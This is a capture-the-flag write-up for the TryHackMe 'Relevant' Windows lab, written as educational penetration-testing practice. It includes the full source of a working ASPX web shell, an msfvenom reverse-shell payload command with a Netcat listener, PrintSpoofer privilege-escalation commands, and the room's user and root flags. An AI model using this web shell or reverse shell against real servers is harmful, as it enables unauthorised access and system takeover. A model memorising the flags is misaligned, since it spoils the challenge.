# Relevant

Penetration Testing Challenge

- [Room information](#room-information)
- [Solution](#solution)
- [References](#references)

## Room information

```text
Type: Penetration Testing Challenge
Difficulty: Medium
Platform: TryHackMe
Operating System: Windows
Tags: SMB, Enumeration, Web Shell, Reverse Shell, Privilege Escalation
```

Room link: https://tryhackme.com/room/relevant

## Solution

### Task 1: Reconnaissance

The first step in a penetration test is reconnaissance. We need to identify the services running on the target machine and determine which ports are open.

We started with an Nmap scan to identify open ports, running services, and their versions.

**Command:**

```bash
nmap -sC -sV -oN relevant_scan.txt <TARGET_IP>
```

**Explanation:**

- `nmap` – Network scanning tool.
- `-sC` – Runs default NSE scripts.
- `-sV` – Detects service versions.
- `-oN` – Saves the scan results in normal output format.
- `<TARGET_IP>` – Target machine IP address.

The scan revealed several open services, including SMB and web services.

<image src="../../Images/Relevant/01-nmap-scan.png" alt="Nmap scan results">

### Task 2: SMB Enumeration

After identifying SMB as an exposed service, we moved to SMB enumeration.

SMB (Server Message Block) is a network protocol used for sharing files and resources between systems.

We used the following command to enumerate available SMB shares.

**Command:**

```bash
smbclient -L //<TARGET_IP>/ -N
```

**Explanation:**

- `smbclient` – Command-line tool for accessing SMB shares.
- `-L` – Lists available shares.
- `-N` – Attempts connection without a password.

We discovered an accessible SMB share named `nt4wrksv`.

<image src="../../Images/Relevant/02-smb-enumeration.png" alt="SMB enumeration results">

### Task 3: Credential Discovery

Next, we connected to the discovered SMB share to inspect its contents.

**Command:**

```bash
smbclient //<TARGET_IP>/nt4wrksv -U Bob
```

After authentication, we listed the available files.

```bash
ls
```

We discovered a file named `passwords.txt`.

We downloaded the file to our Kali machine for inspection.

```bash
get passwords.txt
```

We then examined its contents:

```bash
cat passwords.txt
```

The discovered information provided credentials that helped us continue the enumeration process.

<image src="../../Images/Relevant/02-smb-enumeration.png" alt="SMB share and credential discovery">

### Task 4: Uploading an ASPX Web Shell

After gaining access to the SMB share, we explored the possibility of uploading a file that could be accessed through the web server.

We created an ASPX web shell named `shell.aspx`.

The web shell allowed us to execute Windows commands through HTTP requests.

**Web shell code:**

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>

<script runat="server">
    void Page_Load(object sender, EventArgs e)
    {
        string cmd = Request.QueryString["cmd"];

        if (!String.IsNullOrEmpty(cmd))
        {
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe");
            psi.Arguments = "/c " + cmd;
            psi.UseShellExecute = false;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;

            Process p = Process.Start(psi);

            string output = p.StandardOutput.ReadToEnd();
            string error = p.StandardError.ReadToEnd();

            p.WaitForExit();

            Response.Write(output);
            Response.Write(error);
        }
    }
</script>
```

**Explanation:**

- `Request.QueryString["cmd"]` – Retrieves the command supplied through the URL.
- `ProcessStartInfo` – Configures a process to execute.
- `cmd.exe` – Windows command interpreter.
- `RedirectStandardOutput` – Captures command output.
- `Response.Write()` – Displays the result in the browser.

We uploaded the ASPX file to the SMB share.

**Command:**

```text
put shell.aspx
```

<image src="../../Images/Relevant/03-webshell-upload.png" alt="Uploading the ASPX web shell">

The uploaded file could then be accessed through the web server.

### Task 5: Web Shell Enumeration

Once the web shell was uploaded, we tested whether it was accessible through the web server.

We used the browser to send Windows commands through the `cmd` parameter.

**Example:**

```text
http://<TARGET_IP>:49663/nt4wrksv/shell.aspx?cmd=whoami
```

We also used basic Windows commands to enumerate the system.

```cmd
whoami
```

```cmd
dir
```

```cmd
systeminfo
```

We continued exploring the filesystem and user directories to identify interesting files and locate the user flag.

<image src="../../Images/Relevant/04-aspx-webshell-code.png" alt="ASPX web shell code">

<image src="../../Images/Relevant/05-webshell-directory-listing.png" alt="Web shell directory listing">

<image src="../../Images/Relevant/06-webshell-user-enumeration.png" alt="Windows user directory enumeration">

### Task 6: User Flag

During filesystem enumeration, we located the user flag.

The flag was accessible through the web shell, and we retrieved its contents.

<image src="../../Images/Relevant/07-user-flag.png" alt="User flag">

**User Flag:**

```text
THM{fdk4ka34vk346ksxfr21tg789ktf45}
```

With the user flag captured, we moved on to privilege escalation.

### Task 7: PrintSpoofer

After obtaining initial access, we needed to investigate the privileges available to our current process.

We used the following Windows command:

```cmd
whoami /priv
```

During enumeration, we identified the `SeImpersonatePrivilege` privilege.

This privilege can be abused in certain Windows configurations to impersonate security tokens and potentially obtain elevated privileges.

We used PrintSpoofer as part of the privilege escalation process.

PrintSpoofer is a Windows privilege escalation tool developed by itm4n.

We downloaded the executable and prepared it for use on the target machine.

<image src="../../Images/Relevant/08-printspoofer-download.png" alt="PrintSpoofer download and preparation">

### Task 8: Generating a Reverse Shell

Instead of continuing to interact with the web shell, we decided to establish a reverse shell.

A reverse shell allows the target machine to initiate a connection back to our attacking machine.

We generated an ASPX reverse shell payload using MSFVenom.

**Command:**

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<VPN_IP> LPORT=4444 -f aspx -o revshell.aspx
```

**Explanation:**

- `msfvenom` – Payload generation tool.
- `-p` – Specifies the payload.
- `windows/shell_reverse_tcp` – Windows reverse TCP shell payload.
- `LHOST` – Our Kali VPN IP address.
- `LPORT` – Port on which our listener will receive the connection.
- `-f aspx` – Generates the payload in ASPX format.
- `-o revshell.aspx` – Saves the payload to a file.

We then prepared the generated payload for uploading.

<image src="../../Images/Relevant/09-reverse-shell-generation.png" alt="Generating the reverse shell">

<image src="../../Images/Relevant/10-reverse-shell-payload.png" alt="Reverse shell payload">

### Task 9: Establishing the Reverse Shell

Before triggering the reverse shell, we started a Netcat listener on our Kali machine.

**Command:**

```bash
nc -lvnp 4444
```

**Explanation:**

- `nc` – Netcat utility.
- `-l` – Listen mode.
- `-v` – Verbose output.
- `-n` – Disables DNS resolution.
- `-p 4444` – Listens on port 4444.

After starting the listener, we triggered the uploaded ASPX reverse shell through the web server.

We successfully received a connection from the target machine.

<image src="../../Images/Relevant/11-reverse-shell-connection.png" alt="Netcat reverse shell connection">

### Task 10: Privilege Escalation

After establishing the reverse shell, we continued enumerating the privileges of the current user.

We confirmed the available impersonation privilege using:

```cmd
whoami /priv
```

Since `SeImpersonatePrivilege` was enabled, we used PrintSpoofer to attempt privilege escalation.

**Command:**

```cmd
PrintSpoofer.exe -i -c cmd.exe
```

**Explanation:**

- `PrintSpoofer.exe` – Executes the PrintSpoofer privilege escalation tool.
- `-i` – Interactively launches the specified command.
- `-c` – Specifies the command to execute.
- `cmd.exe` – Launches the Windows command prompt.

The privilege escalation provided an elevated command prompt.

We verified the resulting access using:

```cmd
whoami
```

### Task 11: Root Flag

After obtaining elevated access, we navigated to the Administrator's Desktop.

**Commands:**

```cmd
cd C:\Users\Administrator\Desktop
```

List the directory contents:

```cmd
dir
```

We found the `root.txt` file and retrieved its contents.

```cmd
type root.txt
```

<image src="../../Images/Relevant/12-root-flag.png" alt="Root flag">

**Root Flag:**

```text
THM{1fk5kf469devly1gl320zafgl345pv}
```

Successfully completed the Relevant room!

## References

1. [TryHackMe – Relevant](https://tryhackme.com/room/relevant)
2. [Nmap Documentation](https://nmap.org/book/man.html)
3. [SMBClient Manual](https://www.samba.org/samba/docs/current/man-html/smbclient.1.html)
4. [MSFVenom Documentation](https://docs.metasploit.com/docs/using-metasploit/basics/how-to-use-msfvenom.html)
5. [PrintSpoofer – GitHub](https://github.com/itm4n/PrintSpoofer)
6. [Netcat Manual](https://manpages.debian.org/kali/netcat-traditional/nc.1.en.html)

